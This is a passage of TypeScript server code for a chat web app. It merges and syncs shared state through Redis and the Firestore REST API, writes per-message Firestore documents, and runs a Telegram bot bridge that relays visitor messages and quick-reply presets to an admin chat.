      if (!id) continue;
      const itemUpdated = Number(item.updatedAt || 0);
      if (deletedTimestamps[id] && deletedTimestamps[id] >= itemUpdated) {
        continue;
      }
      const prev = profileMap.get(id);
      if (!prev || itemUpdated >= Number(prev.updatedAt || 0)) {
        profileMap.set(id, item);
        if (deletedTimestamps[id] && itemUpdated > deletedTimestamps[id]) {
          delete deletedTimestamps[id];
        }
      }
    }
  }

  for (const [id, delTs] of Object.entries(deletedTimestamps)) {
    const existing = profileMap.get(id);
    if (existing && delTs >= Number(existing.updatedAt || 0)) {
      profileMap.delete(id);
    }
  }

  return {
    conversations: mergedConversations,
    signInRecords: Array.from(signInMap.values()).slice(0, 200),
    reports: Array.from(reportMap.values()).slice(0, 200),
    providerStatuses: { ...(base.providerStatuses || {}), ...(incoming.providerStatuses || {}) },
    profiles: Array.from(profileMap.values()),
    deletedProfileIds: Object.keys(deletedTimestamps),
    deletedProfileTimestamps: deletedTimestamps,
    profileReviews: mergedReviews,
    telegramMessageMap: tgMap,
    pinnedTelegramThread:
      incoming.pinnedTelegramThread !== undefined
        ? incoming.pinnedTelegramThread
        : base.pinnedTelegramThread,
    lastForwardedTelegramThread:
      incoming.lastForwardedTelegramThread &&
      (!base.lastForwardedTelegramThread ||
        (incoming.lastForwardedTelegramThread.createdAt || 0) >=
          (base.lastForwardedTelegramThread.createdAt || 0))
        ? incoming.lastForwardedTelegramThread
        : base.lastForwardedTelegramThread,
    lastListedTelegramThreads:
      Array.isArray(incoming.lastListedTelegramThreads) &&
      incoming.lastListedTelegramThreads.length > 0
        ? incoming.lastListedTelegramThreads
        : base.lastListedTelegramThreads,
    pendingTelegramMedia:
      incoming.pendingTelegramMedia !== undefined
        ? incoming.pendingTelegramMedia
        : base.pendingTelegramMedia,
    detectedTelegramChats: Array.from(chatMap.values())
      .sort((a, b) => b.lastSeenAt - a.lastSeenAt)
      .slice(0, 20),
    ...(() => {
      const baseMigrated = Boolean(
        base.autoWelcomeMovedToShortcutV1 || base.telegramConfig?.autoWelcomeMovedToShortcutV1
      );
      const incMigrated = Boolean(
        incoming.autoWelcomeMovedToShortcutV1 || incoming.telegramConfig?.autoWelcomeMovedToShortcutV1
      );
      const baseTs = Number(base.telegramPresetsUpdatedAt || 0);
      const incTs = Number(incoming.telegramPresetsUpdatedAt || 0);
      const pickIncoming =
        (incMigrated && !baseMigrated) ||
        (incMigrated === baseMigrated && incTs >= baseTs && incTs > 0);
      const src = pickIncoming ? incoming : baseMigrated && !incMigrated ? base : baseTs > 0 ? base : incoming;
      return {
        telegramQuickPresets: src.telegramQuickPresets ?? base.telegramQuickPresets ?? incoming.telegramQuickPresets,
        autoWelcomeEnabled: src.autoWelcomeEnabled ?? base.autoWelcomeEnabled ?? incoming.autoWelcomeEnabled,
        autoWelcomeMessage: src.autoWelcomeMessage ?? base.autoWelcomeMessage ?? incoming.autoWelcomeMessage,
        autoWelcomeMovedToShortcutV1: Boolean(baseMigrated || incMigrated) || undefined,
        telegramPresetsUpdatedAt: Math.max(baseTs, incTs) || undefined,
      };
    })(),
    ...(() => {
      const baseCfgTs = Number(base.telegramConfigUpdatedAt || 0);
      const incCfgTs = Number(incoming.telegramConfigUpdatedAt || 0);
      const primaryCfg =
        incCfgTs >= baseCfgTs && incoming.telegramConfig
          ? incoming.telegramConfig
          : base.telegramConfig || incoming.telegramConfig;
      const secondaryCfg =
        primaryCfg === incoming.telegramConfig ? base.telegramConfig : incoming.telegramConfig;
      if (!primaryCfg && !secondaryCfg) {
        return {};
      }
      const mergedToken =
        (primaryCfg?.botToken || '').trim() || (secondaryCfg?.botToken || '').trim() || '';
      const mergedChatId =
        (primaryCfg?.adminChatId || '').trim() || (secondaryCfg?.adminChatId || '').trim() || '';
      return {
        telegramConfig: {
          ...(secondaryCfg || {}),
          ...(primaryCfg || {}),
          botToken: mergedToken,
          adminChatId: mergedChatId,
        } as TelegramConfig,
        telegramConfigUpdatedAt: Math.max(baseCfgTs, incCfgTs) || undefined,
      };
    })(),
    telegramForwardedMessageIds: Array.from(
      new Set([
        ...(Array.isArray(base.telegramForwardedMessageIds) ? base.telegramForwardedMessageIds : []),
        ...(Array.isArray(incoming.telegramForwardedMessageIds) ? incoming.telegramForwardedMessageIds : []),
      ])
    ).slice(-500),
    adminPasscodeHash: base.adminPasscodeHash || incoming.adminPasscodeHash || '',
    adminTokenSecret: base.adminTokenSecret || incoming.adminTokenSecret || '',
  };
}

let firestoreReadBackoffUntil = 0;
let lastRemoteSharedHydrateAt = 0;

async function fetchRemoteSharedState(): Promise<Partial<StoredState> | null> {
  const redis = getRedisRestConfig();
  if (redis) {
    try {
      const res = await fetch(`${redis.url}/get/${encodeURIComponent(SHARED_REDIS_KEY)}`, {
        headers: { Authorization: `Bearer ${redis.token}` },
        signal: AbortSignal.timeout(2500),
      });
      if (!res.ok) return null;
      const body = (await res.json()) as { result?: string | null };
      if (!body?.result) return null;
      return JSON.parse(body.result) as Partial<StoredState>;
    } catch {
      return null;
    }
  }

  if (Date.now() < firestoreReadBackoffUntil) {
    return null;
  }

  const sa = getFirebaseServiceAccount();
  if (sa) {
    try {
      const token = await getGoogleDatastoreAccessToken(sa);
      if (token) {
        const projectId =
          (process.env.FIREBASE_PROJECT_ID || '').trim() ||
          sa.project_id ||
          DEFAULT_FIREBASE_PROJECT_ID;
        const dbId = (process.env.FIREBASE_DATABASE_ID || '').trim() || DEFAULT_FIREBASE_DB_ID;
        const docUrl = `https://firestore.googleapis.com/v1/projects/${encodeURIComponent(
          projectId
        )}/databases/${encodeURIComponent(dbId)}/documents/_server_state/shared_v1`;
        const res = await fetch(docUrl, {
          headers: { Authorization: `Bearer ${token}` },
          signal: AbortSignal.timeout(3000),
        });
        if (res.status === 429) {
          firestoreReadBackoffUntil = Date.now() + 5 * 60 * 1000;
          return null;
        }
        if (res.ok) {
          const doc = (await res.json()) as {
            fields?: { payload?: { stringValue?: string } };
          };
          const raw = doc?.fields?.payload?.stringValue;
          if (raw) return JSON.parse(raw) as Partial<StoredState>;
        }
      }
    } catch {
      // fallback to REST key below
    }
  }

  // Direct Firestore REST API fallback using project API Key (works seamlessly across Vercel serverless containers)
  const projectId = (process.env.FIREBASE_PROJECT_ID || '').trim() || DEFAULT_FIREBASE_PROJECT_ID;
  const dbId = (process.env.FIREBASE_DATABASE_ID || '').trim() || DEFAULT_FIREBASE_DB_ID;
  const apiKey = (process.env.FIREBASE_API_KEY || '').trim() || DEFAULT_FIREBASE_API_KEY;
  if (projectId && dbId && apiKey) {
    try {
      const docUrl = `https://firestore.googleapis.com/v1/projects/${encodeURIComponent(
        projectId
      )}/databases/${encodeURIComponent(dbId)}/documents/_server_state/shared_v1?key=${encodeURIComponent(
        apiKey
      )}`;
      const res = await fetch(docUrl, {
        signal: AbortSignal.timeout(3500),
        cache: 'no-store',
      });
      if (res.status === 429) {
        firestoreReadBackoffUntil = Date.now() + 5 * 60 * 1000;
        return null;
      }
      if (res.ok) {
        const doc = (await res.json()) as {
          fields?: { payload?: { stringValue?: string } };
        };
        const raw = doc?.fields?.payload?.stringValue;
        if (raw) return JSON.parse(raw) as Partial<StoredState>;
      }
    } catch {
      return null;
    }
  }

  return null;
}

async function writeRemoteSharedState(nextState: StoredState): Promise<void> {
  const redis = getRedisRestConfig();
  if (redis) {
    try {
      await fetch(`${redis.url}/set/${encodeURIComponent(SHARED_REDIS_KEY)}`, {
        method: 'POST',
        headers: {
          Authorization: `Bearer ${redis.token}`,
          'Content-Type': 'application/json',
        },
        body: JSON.stringify(nextState),
        signal: AbortSignal.timeout(3000),
      });
    } catch {
      // ignore transient network failure
    }
    return;
  }

  const sa = getFirebaseServiceAccount();
  if (sa) {
    try {
      const token = await getGoogleDatastoreAccessToken(sa);
      if (token) {
        const projectId =
          (process.env.FIREBASE_PROJECT_ID || '').trim() ||
          sa.project_id ||
          DEFAULT_FIREBASE_PROJECT_ID;
        const dbId = (process.env.FIREBASE_DATABASE_ID || '').trim() || DEFAULT_FIREBASE_DB_ID;
        const docUrl = `https://firestore.googleapis.com/v1/projects/${encodeURIComponent(
          projectId
        )}/databases/${encodeURIComponent(dbId)}/documents/_server_state/shared_v1`;
        await fetch(docUrl, {
          method: 'PATCH',
          headers: {
            Authorization: `Bearer ${token}`,
            'Content-Type': 'application/json',
          },
          body: JSON.stringify({
            fields: {
              payload: { stringValue: JSON.stringify(nextState) },
              updatedAt: { integerValue: String(Date.now()) },
            },
          }),
          signal: AbortSignal.timeout(3500),
        });
        return;
      }
    } catch {
      // fallback to REST key below
    }
  }

  // Direct Firestore REST API fallback using project API Key
  // Strip private credentials & visitor records before storing into publicly-readable _server_state doc
  const projectId = (process.env.FIREBASE_PROJECT_ID || '').trim() || DEFAULT_FIREBASE_PROJECT_ID;
  const dbId = (process.env.FIREBASE_DATABASE_ID || '').trim() || DEFAULT_FIREBASE_DB_ID;
  const apiKey = (process.env.FIREBASE_API_KEY || '').trim() || DEFAULT_FIREBASE_API_KEY;
  if (projectId && dbId && apiKey) {
    try {
      const {
        adminPasscodeHash: _dropHash,
        adminTokenSecret: _dropSecret,
        signInRecords: _dropSignIns,
        ...publicSafeBase
      } = nextState;
      const safeForPublicFirestore: StoredState = {
        ...publicSafeBase,
        signInRecords: [],
        ...(nextState.telegramConfig
          ? {
              telegramConfig: {
                ...nextState.telegramConfig,
                botToken: '',
              },
            }
          : {}),
      };
      const docUrl = `https://firestore.googleapis.com/v1/projects/${encodeURIComponent(
        projectId
      )}/databases/${encodeURIComponent(dbId)}/documents/_server_state/shared_v1?key=${encodeURIComponent(
        apiKey
      )}`;
      await fetch(docUrl, {
        method: 'PATCH',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          fields: {
            payload: { stringValue: JSON.stringify(safeForPublicFirestore) },
            updatedAt: { integerValue: String(Date.now()) },
          },
        }),
        signal: AbortSignal.timeout(3500),
      });
    } catch {
      // ignore transient network failure
    }
  }
}

const pendingFirestoreWrites = new Set<Promise<void>>();

function trackFirestoreWrite(p: Promise<void>): Promise<void> {
  pendingFirestoreWrites.add(p);
  const tracked = p.finally(() => {
    pendingFirestoreWrites.delete(tracked);
  });
  pendingFirestoreWrites.delete(p);
  pendingFirestoreWrites.add(tracked);
  return tracked;
}

async function flushPendingFirestoreWrites(): Promise<void> {
  if (pendingFirestoreWrites.size === 0) return;
  await Promise.allSettled(Array.from(pendingFirestoreWrites));
}

async function syncMessageToFirestoreRest(
  conversationId: string,
  vid: string,
  pid: string,
  msg: StoredMessage
): Promise<void> {
  const projectId = (process.env.FIREBASE_PROJECT_ID || '').trim() || DEFAULT_FIREBASE_PROJECT_ID;
  const dbId = (process.env.FIREBASE_DATABASE_ID || '').trim() || DEFAULT_FIREBASE_DB_ID;
  const apiKey = (process.env.FIREBASE_API_KEY || '').trim() || DEFAULT_FIREBASE_API_KEY;
  if (!projectId || !dbId || !apiKey) return;

  const baseDocUrl = `https://firestore.googleapis.com/v1/projects/${encodeURIComponent(
    projectId
  )}/databases/${encodeURIComponent(dbId)}/documents`;

  try {
    // 1. Ensure conversation parent doc exists without overwriting unread counters
    const convUrl = `${baseDocUrl}/conversations/${encodeURIComponent(
      conversationId
    )}?updateMask.fieldPaths=conversationId&updateMask.fieldPaths=visitorId&updateMask.fieldPaths=profileId&updateMask.fieldPaths=updatedAt&key=${encodeURIComponent(apiKey)}`;
    const convPromise = fetch(convUrl, {
      method: 'PATCH',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        fields: {
          conversationId: { stringValue: conversationId },
          visitorId: { stringValue: vid },
          profileId: { stringValue: pid },
          updatedAt: { integerValue: String(Date.now()) },
        },
      }),
      signal: AbortSignal.timeout(3000),
    });

    // 2. Write the message subdocument
    const msgUrl = `${baseDocUrl}/conversations/${encodeURIComponent(
      conversationId
    )}/messages/${encodeURIComponent(msg.id)}?key=${encodeURIComponent(apiKey)}`;

    const fields: Record<string, unknown> = {
      id: { stringValue: msg.id },
      senderId: { stringValue: msg.senderId },
      timestamp: { stringValue: msg.timestamp || '' },
      createdAt: { integerValue: String(msg.createdAt || Date.now()) },
      read: { booleanValue: Boolean(msg.read) },
      deliveryStatus: { stringValue: msg.deliveryStatus || 'delivered' },
    };
    if (msg.visitorId) fields.visitorId = { stringValue: msg.visitorId };
    if (msg.text) fields.text = { stringValue: msg.text.slice(0, 4000) };
    if (msg.originalText) fields.originalText = { stringValue: msg.originalText.slice(0, 4000) };
    if (msg.detectedLanguage) fields.detectedLanguage = { stringValue: msg.detectedLanguage };
    if (msg.detectedLanguageName) fields.detectedLanguageName = { stringValue: msg.detectedLanguageName };
    if (msg.translatedTextEn) fields.translatedTextEn = { stringValue: msg.translatedTextEn.slice(0, 4000) };
    if (msg.translatedLang) fields.translatedLang = { stringValue: msg.translatedLang };
    if (msg.translatedLangName) fields.translatedLangName = { stringValue: msg.translatedLangName };
    if (msg.tapType) fields.tapType = { stringValue: msg.tapType };
    if (msg.mediaType) fields.mediaType = { stringValue: msg.mediaType };
    if (msg.imageUrl) fields.imageUrl = { stringValue: msg.imageUrl };
    if (msg.videoUrl) fields.videoUrl = { stringValue: msg.videoUrl };
    if (msg.videoDuration) fields.videoDuration = { stringValue: msg.videoDuration };
    if (msg.thumbnailUrl) fields.thumbnailUrl = { stringValue: msg.thumbnailUrl };
    if (typeof msg.isExpiring === 'boolean') fields.isExpiring = { booleanValue: msg.isExpiring };
    if (typeof msg.isExpired === 'boolean') fields.isExpired = { booleanValue: msg.isExpired };
    if (typeof msg.viewOnceSeconds === 'number') {
      fields.viewOnceSeconds = { integerValue: String(Math.round(msg.viewOnceSeconds)) };
    }
    if (msg.isAudio) fields.isAudio = { booleanValue: true };
    if (msg.audioUrl) fields.audioUrl = { stringValue: msg.audioUrl };
    if (msg.audioDuration) fields.audioDuration = { stringValue: msg.audioDuration };
    if (typeof msg.isLocation === 'boolean') fields.isLocation = { booleanValue: msg.isLocation };
    if (msg.locationName) fields.locationName = { stringValue: msg.locationName };
    if (msg.readAt) fields.readAt = { stringValue: msg.readAt };
    if (typeof msg.readByAdmin === 'boolean') fields.readByAdmin = { booleanValue: msg.readByAdmin };
    if (typeof msg.editedAt === 'number') {
      fields.editedAt = { integerValue: String(Math.round(msg.editedAt)) };
    }

    const msgPromise = fetch(msgUrl, {
      method: 'PATCH',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ fields }),
      signal: AbortSignal.timeout(3000),
    });

    await Promise.allSettled([convPromise, msgPromise]);
  } catch {
    // ignore
  }
}

function applyAutoWelcomeShortcutMigration(): boolean {
  const alreadyMigrated = Boolean(
    state.autoWelcomeMovedToShortcutV1 || state.telegramConfig?.autoWelcomeMovedToShortcutV1
  );
  if (alreadyMigrated) return false;

  const welcomeMsg =
    (state.autoWelcomeMessage || '').trim() ||
    (state.telegramConfig?.autoWelcomeMessage || '').trim() ||
    DEFAULT_AUTO_WELCOME_MESSAGE;
  const currentPresets =
    state.telegramQuickPresets && state.telegramQuickPresets.length > 0
      ? state.telegramQuickPresets
      : state.telegramConfig?.quickPresets || DEFAULT_TELEGRAM_QUICK_PRESETS;
  const nextPresets = ensureWelcomePresetInList(currentPresets, welcomeMsg);
  const now = Date.now();

  state.autoWelcomeEnabled = false;
  state.autoWelcomeMessage = welcomeMsg;
  state.autoWelcomeMovedToShortcutV1 = true;
  state.telegramQuickPresets = nextPresets;
  state.telegramPresetsUpdatedAt = Math.max(Number(state.telegramPresetsUpdatedAt || 0) + 1, now);
  state.telegramConfig = {
    ...(state.telegramConfig || {
      botToken: '',
      adminChatId: '',
      enabled: true,
      forwardMessages: true,
      forwardSignIns: true,
      forwardReports: true,
    }),
    quickPresets: nextPresets,
    autoWelcomeEnabled: false,
    autoWelcomeMessage: welcomeMsg,
    autoWelcomeMovedToShortcutV1: true,
  };
  state.telegramConfigUpdatedAt = Math.max(Number(state.telegramConfigUpdatedAt || 0) + 1, now);
  return true;
}

async function hydrateSharedState(maxAgeMs = 0): Promise<void> {
  state = mergeStoredStates(loadState(), state);
  const now = Date.now();
  if (maxAgeMs > 0 && lastRemoteSharedHydrateAt > 0 && now - lastRemoteSharedHydrateAt < maxAgeMs) {
    telegramConfig = loadTelegramConfig();
    return;
  }
  const remote = await fetchRemoteSharedState();
  lastRemoteSharedHydrateAt = Date.now();
  if (remote) {
    state = mergeStoredStates(remote as StoredState, state);
    if (Array.isArray(state.detectedTelegramChats) && state.detectedTelegramChats.length > 0) {
      detectedChats = state.detectedTelegramChats;
    }
  }
  const didMigrate = applyAutoWelcomeShortcutMigration();
  if (remote || didMigrate) {
    try {
      ensureDir();
      fs.writeFileSync(STORE_PATH, JSON.stringify(state));
    } catch {
      // ignore
    }
  }
  telegramConfig = loadTelegramConfig();
  if (didMigrate) {
    saveTelegramConfig();
    await writeRemoteSharedState(state).catch(() => {});
  }
}

async function persistSharedState(options?: { skipRemoteRefetchIfRecentMs?: number }): Promise<void> {
  if (!stateDirtyForRemote && getStorageBackend() === 'ephemeral-tmp') {
    await flushPendingFirestoreWrites();
    return;
  }
  const skipRefetch =
    typeof options?.skipRemoteRefetchIfRecentMs === 'number' &&
    lastRemoteSharedHydrateAt > 0 &&
    Date.now() - lastRemoteSharedHydrateAt < options.skipRemoteRefetchIfRecentMs;
  const remote = skipRefetch ? null : await fetchRemoteSharedState();
  if (remote) {
    state = mergeStoredStates(remote as StoredState, state);
  }
  saveState();
  await Promise.all([writeRemoteSharedState(state), flushPendingFirestoreWrites()]);
  lastRemoteSharedHydrateAt = Date.now();
  stateDirtyForRemote = false;
}

function getEnvTelegramToken(): string {
  return (process.env.TELEGRAM_BOT_TOKEN || process.env.TG_BOT_TOKEN || '').trim();
}

function getEnvTelegramChatId(): string {
  return (process.env.TELEGRAM_ADMIN_CHAT_ID || process.env.TG_ADMIN_CHAT_ID || '').trim();
}

function loadTelegramConfig(): TelegramConfig {
  const envToken = getEnvTelegramToken();
  const envChatId = getEnvTelegramChatId();
  const envEnabled =
    process.env.TELEGRAM_BRIDGE_ENABLED === 'false'
      ? false
      : Boolean(envToken || process.env.TELEGRAM_BRIDGE_ENABLED === 'true');

  let fileCfg: Partial<TelegramConfig> = {};
  try {
    ensureDir();
    if (fs.existsSync(TELEGRAM_CONFIG_PATH)) {
      fileCfg = JSON.parse(fs.readFileSync(TELEGRAM_CONFIG_PATH, 'utf-8')) as Partial<TelegramConfig>;
    }
  } catch {
    // ignore
  }

  const stateCfg = state.telegramConfig;
  const botToken = envToken || (fileCfg.botToken || '').trim() || (stateCfg?.botToken || '').trim();
  const adminChatId = envChatId || (fileCfg.adminChatId || '').trim() || (stateCfg?.adminChatId || '').trim();
  const enabled =
    envEnabled ||
    (typeof fileCfg.enabled === 'boolean' ? fileCfg.enabled : false) ||
    (typeof stateCfg?.enabled === 'boolean' ? stateCfg.enabled : false) ||
    Boolean(botToken && adminChatId);

  return {
    botToken,
    adminChatId,
    enabled,
    forwardMessages: typeof fileCfg.forwardMessages === 'boolean' ? fileCfg.forwardMessages : stateCfg?.forwardMessages !== false,
    forwardSignIns: typeof fileCfg.forwardSignIns === 'boolean' ? fileCfg.forwardSignIns : stateCfg?.forwardSignIns !== false,
    forwardReports: typeof fileCfg.forwardReports === 'boolean' ? fileCfg.forwardReports : stateCfg?.forwardReports !== false,
    botUsername: fileCfg.botUsername || stateCfg?.botUsername || '',
    quickPresets: normalizeQuickPresets(fileCfg.quickPresets || stateCfg?.quickPresets),
    autoWelcomeEnabled:
      typeof fileCfg.autoWelcomeEnabled === 'boolean'
        ? fileCfg.autoWelcomeEnabled
        : typeof stateCfg?.autoWelcomeEnabled === 'boolean'
        ? stateCfg.autoWelcomeEnabled
        : DEFAULT_AUTO_WELCOME_ENABLED,
    autoWelcomeMessage:
      (fileCfg.autoWelcomeMessage || '').trim() ||
      (stateCfg?.autoWelcomeMessage || '').trim() ||
      DEFAULT_AUTO_WELCOME_MESSAGE,
    autoWelcomeMovedToShortcutV1:
      typeof state.autoWelcomeMovedToShortcutV1 === 'boolean'
        ? state.autoWelcomeMovedToShortcutV1
        : typeof stateCfg?.autoWelcomeMovedToShortcutV1 === 'boolean'
        ? stateCfg.autoWelcomeMovedToShortcutV1
        : Boolean(fileCfg.autoWelcomeMovedToShortcutV1),
  };
}

let telegramConfig: TelegramConfig = loadTelegramConfig();
let detectedChats: DetectedTelegramChat[] = state.detectedTelegramChats || [];
let telegramLastError: string | null = null;
let lastRegisteredWebhookUrl = '';
let lastWebhookSecretSynced = '';
let lastWebhookVerifiedAt = 0;
let lastKnownOrigin = '';

function saveTelegramConfig() {
  try {
    ensureDir();
    fs.writeFileSync(TELEGRAM_CONFIG_PATH, JSON.stringify(telegramConfig));
  } catch {
    // ignore
  }
}

function sanitizeIdPart(val: string, fallback: string): string {
  const cleaned = String(val || '').replace(/[^a-zA-Z0-9_\-]/g, '_');
  return cleaned || fallback;
}

function makeConversationId(visitorId: string, profileId: string): string {
  return `${sanitizeIdPart(visitorId, 'visitor_default')}__${sanitizeIdPart(profileId, 'profile')}`;
}

function escapeHtml(value: string): string {
  return String(value || '')
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;');
}

function maskToken(token: string): string {
  if (!token) return '';
  if (token.length <= 12) return '••••••';
  return `${token.slice(0, 6)}••••••${token.slice(-4)}`;
}

function getActiveQuickPresets(): TelegramQuickPreset[] {
  if (Array.isArray(state.telegramQuickPresets) && state.telegramQuickPresets.length > 0) {
    return normalizeQuickPresets(state.telegramQuickPresets);
  }
  return normalizeQuickPresets(telegramConfig.quickPresets);
}

function isAutoWelcomeEnabled(): boolean {
  if (typeof state.autoWelcomeEnabled === 'boolean') return state.autoWelcomeEnabled;
  if (typeof telegramConfig.autoWelcomeEnabled === 'boolean') return telegramConfig.autoWelcomeEnabled;
  return DEFAULT_AUTO_WELCOME_ENABLED;
}

function getAutoWelcomeMessage(): string {
  if (typeof state.autoWelcomeMessage === 'string' && state.autoWelcomeMessage.trim()) {
    return state.autoWelcomeMessage;
  }
  return telegramConfig.autoWelcomeMessage || DEFAULT_AUTO_WELCOME_MESSAGE;
}

function getTelegramPublicStatus() {
  const combinedChats =
    state.detectedTelegramChats && state.detectedTelegramChats.length > 0
      ? state.detectedTelegramChats
      : detectedChats;
  const storageBackend = getStorageBackend();
  const envConfigured = Boolean(getEnvTelegramToken());
  const requiresServerEnvToken =
    !envConfigured &&
    (storageBackend === 'firestore-rest' || storageBackend === 'ephemeral-tmp');
  let forwardingBlockedReason: string | undefined;
  if (!telegramConfig.enabled) {
    forwardingBlockedReason = 'Telegram bridge is disabled.';
  } else if (!telegramConfig.botToken) {
    forwardingBlockedReason =
      'Telegram Bot Token is missing on this serverless instance. Set TELEGRAM_BOT_TOKEN in Vercel Environment Variables and redeploy.';
  } else if (!telegramConfig.adminChatId) {
    forwardingBlockedReason = 'Admin Chat ID is missing. Set TELEGRAM_ADMIN_CHAT_ID in Vercel Environment Variables.';
  } else if (!telegramConfig.forwardMessages) {
    forwardingBlockedReason = 'Forward Visitor Messages toggle is turned off.';
  }

  return {
    enabled: telegramConfig.enabled,
    hasBotToken: Boolean(telegramConfig.botToken),
    botTokenMasked: maskToken(telegramConfig.botToken),
    botUsername: telegramConfig.botUsername || '',
    adminChatId: telegramConfig.adminChatId || '',
    forwardMessages: telegramConfig.forwardMessages,
    forwardSignIns: telegramConfig.forwardSignIns,
    forwardReports: telegramConfig.forwardReports,
    connected: Boolean(telegramConfig.enabled && telegramConfig.botToken && telegramConfig.adminChatId),
    polling: Boolean(lastRegisteredWebhookUrl),
    lastError: telegramLastError,
    lastPollAt: Date.now(),
    envConfigured,
    detectedChats: combinedChats,
    quickPresets: getActiveQuickPresets(),
    autoWelcomeEnabled: isAutoWelcomeEnabled(),
    autoWelcomeMessage: getAutoWelcomeMessage(),
    storageBackend,
    sharedStorageConfigured: storageBackend !== 'ephemeral-tmp',
    requiresServerEnvToken,
    forwardingBlockedReason,
    webhookUrl: lastRegisteredWebhookUrl || undefined,
    geminiTranslationReady: hasGeminiTranslationConfigured(),
  };
}

async function callTelegramApi<T = unknown>(
  token: string,
  method: string,
  body?: Record<string, unknown>
): Promise<{ ok: boolean; result?: T; description?: string }> {
  const res = await fetch(`https://api.telegram.org/bot${token}/${method}`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: body ? JSON.stringify(body) : undefined,
    signal: AbortSignal.timeout(5000),
  });
  return (await res.json()) as { ok: boolean; result?: T; description?: string };
}

function normalizeShortcutLabel(raw: string): string {
  return String(raw || '')
    .replace(/\uFE0F/g, '')
    .replace(/\s+/g, ' ')
    .trim()
    .toLowerCase();
}

function buildAlertInlineKeyboard(): Record<string, unknown> {
  const presets = getActiveQuickPresets().slice(0, 12);
  const rows: Array<Array<{ text: string; callback_data: string }>> = [];
  for (let i = 0; i < presets.length; i += 2) {
    rows.push(
      presets.slice(i, i + 2).map((p) => ({
        text: p.label,
        callback_data: `qr:${p.id}`.slice(0, 64),
      }))
    );
  }
  rows.push([
    { text: '📌 Pin Thread', callback_data: 'qa:pin' },
    { text: '📋 All Threads', callback_data: 'qa:threads' },
  ]);
  return { inline_keyboard: rows };
}

function buildThreadsInlineKeyboard(
  threads: Array<{ visitorLabel: string; providerName: string }>,
  hasPinned = Boolean(state.pinnedTelegramThread)
): Record<string, unknown> {
  const rows: Array<Array<{ text: string; callback_data: string }>> = [];
  threads.slice(0, 8).forEach((t, idx) => {
    const shortVisitor = t.visitorLabel.length > 18 ? `${t.visitorLabel.slice(0, 17)}…` : t.visitorLabel;
    const shortProvider = t.providerName.length > 16 ? `${t.providerName.slice(0, 15)}…` : t.providerName;
    rows.push([
      {
        text: `📌 #${idx + 1} ${shortVisitor} → ${shortProvider}`,
        callback_data: `qa:pin_idx:${idx}`,
      },
    ]);
  });
  if (hasPinned) {
    rows.push([{ text: '🔓 Unpin Active Thread', callback_data: 'qa:unpin' }]);
  }
  return { inline_keyboard: rows };
}

function buildPersistentMenuKeyboard(): Record<string, unknown> {
  const presets = getActiveQuickPresets().slice(0, 12);
  const rows: Array<Array<{ text: string }>> = [];
  for (let i = 0; i < presets.length; i += 2) {
    rows.push(presets.slice(i, i + 2).map((p) => ({ text: p.label })));
  }
  rows.push([{ text: '📋 Threads' }, { text: '🔓 Unpin' }]);
  return {
    keyboard: rows,
    resize_keyboard: true,
    is_persistent: true,
  };
}

async function answerTelegramCallbackQuery(callbackQueryId: string, text?: string) {
  const token = telegramConfig.botToken;
  if (!token || !callbackQueryId) return;
  try {
    await callTelegramApi(token, 'answerCallbackQuery', {
      callback_query_id: callbackQueryId,
      ...(text ? { text: text.slice(0, 190), show_alert: false } : {}),
    });
  } catch {
    // Non-fatal
  }
}

async function registerTelegramBotCommands(token: string) {
  if (!token) return;
  try {
    await callTelegramApi(token, 'setMyCommands', {
      commands: [
        { command: 'menu', description: 'Show zero-typing quick-reply keyboard' },
        { command: 'threads', description: 'List active visitor threads with pin buttons' },
        { command: 'unpin', description: 'Clear active thread pin' },
        { command: 'help', description: 'Show Telegram dispatch instructions' },
      ],
    });
  } catch {
    // Non-fatal
  }
}

function buildSentConfirmationKeyboard(): Record<string, unknown> {
  return {
    inline_keyboard: [
      [
        { text: '🗑️ Unsend', callback_data: 'qa:unsend' },
        { text: '📌 Pin Thread', callback_data: 'qa:pin' },
        { text: '📋 All Threads', callback_data: 'qa:threads' },
      ],
    ],
  };
}

async function editTelegramMessageText(chatId: string, messageId: number, html: string) {
  const token = telegramConfig.botToken;
  if (!token || !chatId || !messageId) return;
  try {
    await callTelegramApi(token, 'editMessageText', {
      chat_id: chatId,
      message_id: messageId,
      text: html,
      parse_mode: 'HTML',
      disable_web_page_preview: true,
    });
  } catch {
    // Non-fatal
  }
}

function updateDispatchedTelegramMessageText(
  conversationId: string,
  messageId: string,
  newText: string,
  translationExtra?: Partial<StoredMessage>
): StoredMessage | null {
  const conv = state.conversations[conversationId];
  if (!conv || !Array.isArray(conv.messages)) return null;
  const idx = conv.messages.findIndex((m) => m.id === messageId);
  if (idx === -1) return null;
  const updatedMsg: StoredMessage = {
    ...conv.messages[idx],
    text: newText,
    originalText: translationExtra?.originalText,
    translatedTextEn: translationExtra?.translatedTextEn,
    detectedLanguage: translationExtra?.detectedLanguage,
    detectedLanguageName: translationExtra?.detectedLanguageName,
    translatedLang: translationExtra?.translatedLang,
    translatedLangName: translationExtra?.translatedLangName,
    editedAt: Date.now(),
  };
  conv.messages[idx] = updatedMsg;
  if (conv.lastMessage?.id === messageId) {
    conv.lastMessage = updatedMsg;
  }
  conv.updatedAt = Date.now();
  state.conversations[conversationId] = conv;
  saveState();
  void trackFirestoreWrite(
    syncMessageToFirestoreRest(conversationId, conv.visitorId, conv.profileId, updatedMsg)
  );
  return updatedMsg;
}

function deleteDispatchedTelegramMessage(conversationId: string, messageId: string): boolean {
  const conv = state.conversations[conversationId];
  if (!conv || !Array.isArray(conv.messages)) return false;
  const beforeLen = conv.messages.length;
  conv.messages = conv.messages.filter((m) => m.id !== messageId);
  if (conv.messages.length === beforeLen && !(conv.deletedMessageIds || []).includes(messageId)) {
    return false;
  }
  conv.deletedMessageIds = Array.from(new Set([...(conv.deletedMessageIds || []), messageId])).slice(-50);
  conv.lastMessage =
    conv.messages[conv.messages.length - 1] || {
      id: '0',
      senderId: 'me',
      text: '',
      timestamp: '',
      read: true,
    };
  conv.updatedAt = Date.now();
  state.conversations[conversationId] = conv;
  saveState();
  return true;
}

async function sendTelegramText(
  chatId: string,
  html: string,
  options?: { replyToMessageId?: number; replyMarkup?: Record<string, unknown> }
) {
  if (!telegramConfig.botToken || !chatId) return null;
  const safeText = html.length > 4000 ? `${html.slice(0, 3996)}…` : html;
